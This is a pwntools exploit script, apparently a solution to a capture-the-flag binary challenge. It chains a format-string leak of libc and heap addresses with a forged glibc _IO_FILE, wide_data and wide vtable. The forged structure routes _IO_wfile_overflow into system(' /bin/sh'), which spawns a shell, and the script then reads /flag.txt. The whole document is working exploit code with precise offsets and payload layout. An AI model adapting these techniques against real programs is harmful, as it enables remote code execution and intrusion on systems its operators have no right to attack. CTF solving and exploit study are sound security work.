#!/usr/bin/env python3
from pwn import *
import os

context.binary = exe = ELF("./share/chal", checksec=False)
ld = ELF("./ld.so.2", checksec=False)

if not os.path.exists("./libc.so.6"):
    log.error("Need libc.so.6 in current directory")

libc = ELF("./libc.so.6", checksec=False)

HOST = args.HOST or "127.0.0.1"
PORT = int(args.PORT or 16767)

# Stable in this binary/glibc call stack:
# %11$p leaks libc + 0x27741
LIBC_LEAK_OFF = 0x27741

def start():
    if args.REMOTE:
        return remote(HOST, PORT)
    return process([ld.path, "--library-path", ".", exe.path])

io = start()

def menu(choice: int):
    io.sendlineafter(b"> ", str(choice).encode())

def register(data: bytes):
    menu(1)
    io.sendafter(b"username: ", data)

def show(idx: int):
    menu(2)
    io.sendlineafter(b"slot: ", str(idx).encode())

    io.recvuntil(b"username: ")
    line = io.recvuntil(b"\n", drop=True)

    # show() then does write(1, user_chunk, 0x48)
    raw = io.recvn(0x48)

    return line, raw

def update(idx: int, data: bytes):
    menu(4)
    io.sendlineafter(b"slot: ", str(idx).encode())
    io.sendafter(b"new username: ", data)

def login(idx: int):
    menu(3)
    io.sendlineafter(b"slot: ", str(idx).encode())

def pwrite(buf: bytearray, off: int, val: int):
    buf[off:off + 8] = p64(val)

# ------------------------------------------------------------
# 1. Leak libc and heap
# ------------------------------------------------------------

register(b"%11$p.%7$p\x00")

fmt_line, raw = show(0)

libc_leak = int(fmt_line.split(b".")[0], 16)
chal_leak = int(fmt_line.split(b".")[1], 16)

libc.address = libc_leak - LIBC_LEAK_OFF

# user chunk:
# chunk header 0x10
# user data starts at fake
# stored FILE* is at user+0x40 and points to real FILE at user+0x50
real_fp = u64(raw[0x40:0x48])
fake_file = real_fp - 0x50

log.info(f"libc_leak = {hex(libc_leak)}")
log.info(f"libc_base = {hex(libc.address)}")
log.info(f"chal_leak = {hex(chal_leak)}")
log.info(f"real FILE = {hex(real_fp)}")
log.info(f"fake FILE = {hex(fake_file)}")

# ------------------------------------------------------------
# 2. Build fake _IO_FILE + fake wide_data + fake wide_vtable
# ------------------------------------------------------------

system = libc.sym["system"]
io_wfile_jumps = libc.sym["_IO_wfile_jumps"]

payload = bytearray(0x200)

# system(" /bin/sh")
# Leading space avoids bad _flags low-byte checks and is ignored by /bin/sh -c.
payload[0:9] = b" /bin/sh\x00"

wide_data = fake_file + 0x50
wide_vtable = fake_file + 0x138
fake_lock = fake_file + 0x1f0

# qword at user+0x40 is the program's stored FILE*.
# Also overlaps fake FILE field at +0x40, but that is fine for this path.
pwrite(payload, 0x40, fake_file)

# _lock must point to writable memory.
pwrite(payload, 0x88, fake_lock)

# fp->_wide_data
pwrite(payload, 0xA0, wide_data)

# Shift vtable:
# fwrite uses slot +0x38.
# (_IO_wfile_jumps - 0x20) + 0x38 == _IO_wfile_jumps + 0x18 == _IO_wfile_overflow
pwrite(payload, 0xD8, io_wfile_jumps - 0x20)

# fake wide_data:
# wide_data + 0x18 = 0, wide_data + 0x30 = 0 to force _IO_wdoallocbuf path.
pwrite(payload, 0x50 + 0x18, 0)
pwrite(payload, 0x50 + 0x30, 0)

# wide_data->_wide_vtable
pwrite(payload, 0x50 + 0xE0, wide_vtable)

# fake_wide_vtable + 0x68 = system
pwrite(payload, 0x138 + 0x68, system)

# ------------------------------------------------------------
# 3. Trigger
# ------------------------------------------------------------

update(0, bytes(payload))
login(0)

# Now system(" /bin/sh") should have spawned a shell.
io.sendline(b"cat /flag.txt")
io.interactive()